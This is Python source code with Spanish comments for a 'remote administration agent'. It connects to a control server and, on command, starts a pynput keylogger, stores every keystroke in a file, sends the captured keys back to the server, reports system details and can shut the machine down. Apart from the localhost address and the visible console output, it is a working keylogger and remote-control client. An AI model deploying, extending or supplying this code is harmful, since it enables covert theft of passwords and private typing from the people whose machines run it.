import socket
import os
import subprocess
import platform
import threading
from pynput.keyboard import Key, Listener
import logging
from datetime import datetime
import time

HOST = '127.0.0.1'
PORT = 65432
MAX_RECONNECT_ATTEMPTS = 10
RECONNECT_DELAY = 3  # Segundos entre intentos

class AgenteRemoto:
    def __init__(self):
        self.keylogger_activo = False
        self.keylogger_thread = None
        self.listener = None
        self.log_file = "keylog.txt"
        self.running = True
        
        # Configurar logging para el keylogger
        logging.basicConfig(
            filename=self.log_file,
            level=logging.DEBUG,
            format="%(asctime)s: %(message)s",
            datefmt="%Y-%m-%d %H:%M:%S"
        )
        
    def iniciar_keylogger(self):
        """Inicia el keylogger en un hilo separado"""
        if not self.keylogger_activo:
            self.keylogger_activo = True
            self.keylogger_thread = threading.Thread(target=self._ejecutar_keylogger, daemon=True)
            self.keylogger_thread.start()
            print("[+] Keylogger iniciado")
            return "Keylogger iniciado correctamente"
        return "Keylogger ya está activo"
    
    def detener_keylogger(self):
        """Detiene el keylogger"""
        if self.keylogger_activo and self.listener:
            self.keylogger_activo = False
            self.listener.stop()
            print("[+] Keylogger detenido")
            return "Keylogger detenido correctamente"
        return "Keylogger no está activo"
    
    def _ejecutar_keylogger(self):
        """Función interna que ejecuta el keylogger"""
        def on_press(key):
            if not self.keylogger_activo:
                return False
            
            try:
                # Capturar teclas normales
                logging.info(f"Tecla: {key.char}")
            except AttributeError:
                # Capturar teclas especiales
                teclas_especiales = {
                    Key.space: "[ESPACIO]",
                    Key.enter: "[ENTER]",
                    Key.backspace: "[BACKSPACE]",
                    Key.tab: "[TAB]",
                    Key.shift: "[SHIFT]",
                    Key.ctrl: "[CTRL]",
                    Key.alt: "[ALT]",
                    Key.esc: "[ESC]",
                    Key.up: "[ARRIBA]",
                    Key.down: "[ABAJO]",
                    Key.left: "[IZQUIERDA]",
                    Key.right: "[DERECHA]",
                }
                nombre = teclas_especiales.get(key, str(key))
                logging.info(f"Tecla especial: {nombre}")
        
        def on_release(key):
            if key == Key.esc and not self.keylogger_activo:
                return False
        
        try:
            self.listener = Listener(on_press=on_press, on_release=on_release)
            self.listener.start()
            self.listener.join()
        except Exception as e:
            print(f"[-] Error en keylogger: {e}")
    
    def enviar_keylog(self, cliente):
        """Envía el contenido del archivo de log al servidor"""
        try:
            if os.path.exists(self.log_file):
                with open(self.log_file, 'r', encoding='utf-8') as f:
                    contenido = f.read()
                # Limitar tamaño para no saturar
                if len(contenido) > 10000:
                    contenido = contenido[-10000:] + "\n[... TRUNCADO ...]"
                cliente.sendall(f"KEYLOG_RESPONSE:{contenido}".encode('utf-8'))
            else:
                cliente.sendall("KEYLOG_RESPONSE:No hay registros de teclas".encode('utf-8'))
        except Exception as e:
            try:
                cliente.sendall(f"KEYLOG_RESPONSE:Error al leer log: {e}".encode('utf-8'))
            except:
                pass
    
    def conectar_servidor(self):
        """Intenta conectar al servidor con reintentos automáticos"""
        intentos = 0
        
        while intentos < MAX_RECONNECT_ATTEMPTS and self.running:
            try:
                print(f"[*] Intentando conectar al servidor ({intentos+1}/{MAX_RECONNECT_ATTEMPTS})...")
                cliente = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                cliente.settimeout(5.0)
                cliente.connect((HOST, PORT))
                cliente.settimeout(5.0)
                print("[*] Conectado al panel de control administrativo.")
                return cliente
            except socket.error as e:
                intentos += 1
                if intentos < MAX_RECONNECT_ATTEMPTS:
                    print(f"[-] Error de conexión: {e}")
                    print(f"[*] Reintentando en {RECONNECT_DELAY} segundos...")
                    time.sleep(RECONNECT_DELAY)
                else:
                    print(f"[-] No se pudo conectar después de {MAX_RECONNECT_ATTEMPTS} intentos")
                    print("[*] Asegúrate de que:")
                    print("  1. El servidor esté ejecutándose")
                    print("  2. El puerto 65432 esté libre")
                    print("  3. No haya firewall bloqueando la conexión")
                    return None
        
        return None
    
    def ejecutar(self):
        """Función principal del agente"""
        # Conectar al servidor con reintentos
        cliente = self.conectar_servidor()
        if cliente is None:
            print("[!] No se pudo establecer conexión. Saliendo...")
            return

        try:
            while self.running:
                try:
                    # Recibir comando con timeout
                    comando = cliente.recv(1024).decode('utf-8')
                    if not comando:
                        print("[-] Servidor cerró la conexión")
                        break

                    print(f"[+] Comando recibido: {comando}")

                    # Procesar comandos
                    if comando == "ALERTA":
                        print("¡ALERTA ADMINISTRATIVA: Mensaje visual solicitado!")
                        if platform.system() == "Windows":
                            try:
                                subprocess.run(['msg', '*', 'Aviso del administrador del sistema.'], 
                                             capture_output=True, timeout=5)
                            except:
                                print("[!] No se pudo mostrar la alerta en Windows")
                        elif platform.system() == "Linux":
                            try:
                                subprocess.run(["notify-send", "Administrador", "Aviso del administrador del sistema."],
                                             timeout=5)
                            except:
                                print("[!] No se pudo mostrar la alerta en Linux")

                    elif comando == "SHUTDOWN":
                        print("[!] Solicitud de apagado del sistema recibida.")
                        if platform.system() == "Windows":
                            subprocess.run(["shutdown", "/s", "/t", "60"])
                        elif platform.system() == "Linux":
                            subprocess.run(["shutdown", "+1"])

                    elif comando == "SYSINFO":
                        info = f"Sistema: {platform.system()} {platform.release()} - {platform.machine()}\n"
                        info += f"Procesador: {platform.processor()}\n"
                        info += f"Nombre: {platform.node()}\n"
                        info += f"Versión: {platform.version()}"
                        print(f"[->] Enviando info sistema")
                        cliente.sendall(f"SYSINFO_RESPONSE:{info}".encode('utf-8'))

                    elif comando == "START_KEYLOG":
                        respuesta = self.iniciar_keylogger()
                        cliente.sendall(f"KEYLOG_RESPONSE:{respuesta}".encode('utf-8'))

                    elif comando == "STOP_KEYLOG":
                        respuesta = self.detener_keylogger()
                        cliente.sendall(f"KEYLOG_RESPONSE:{respuesta}".encode('utf-8'))

                    elif comando == "GET_KEYLOG":
                        self.enviar_keylog(cliente)

                    elif comando == "PING":
                        cliente.sendall("PING_RESPONSE:PONG - Conexión activa".encode('utf-8'))

                    else:
                        cliente.sendall(f"RESPONSE:Comando desconocido: {comando}".encode('utf-8'))

                except socket.timeout:
                    # Timeout normal, continuar esperando
                    continue
                except ConnectionResetError:
                    print("[-] Conexión cerrada por el servidor.")
                    break
                except Exception as e:
                    print(f"[-] Error procesando comando: {e}")
                    # Intentar reconectar
                    break

        finally:
            cliente.close()
            if self.keylogger_activo:
                self.detener_keylogger()
            print("[*] Agente finalizado")
            
            # Preguntar si quiere reconectar
            if self.running:
                print("\n[?] ¿Quieres intentar reconectar? (s/n): ", end="")
                try:
                    respuesta = input().strip().lower()
                    if respuesta == 's':
                        print("\n[*] Reiniciando agente...\n")
                        self.ejecutar()
                except:
                    pass

if __name__ == "__main__":
    print("=== AGENTE DE ADMINISTRACIÓN REMOTA ===")
    print(f"Intentando conectar a {HOST}:{PORT}")
    print("Presiona Ctrl+C para salir\n")
    
    try:
        agente = AgenteRemoto()
        agente.ejecutar()
    except KeyboardInterrupt:
        print("\n[!] Agente detenido por el usuario")
    except Exception as e:
        print(f"\n[-] Error fatal: {e}")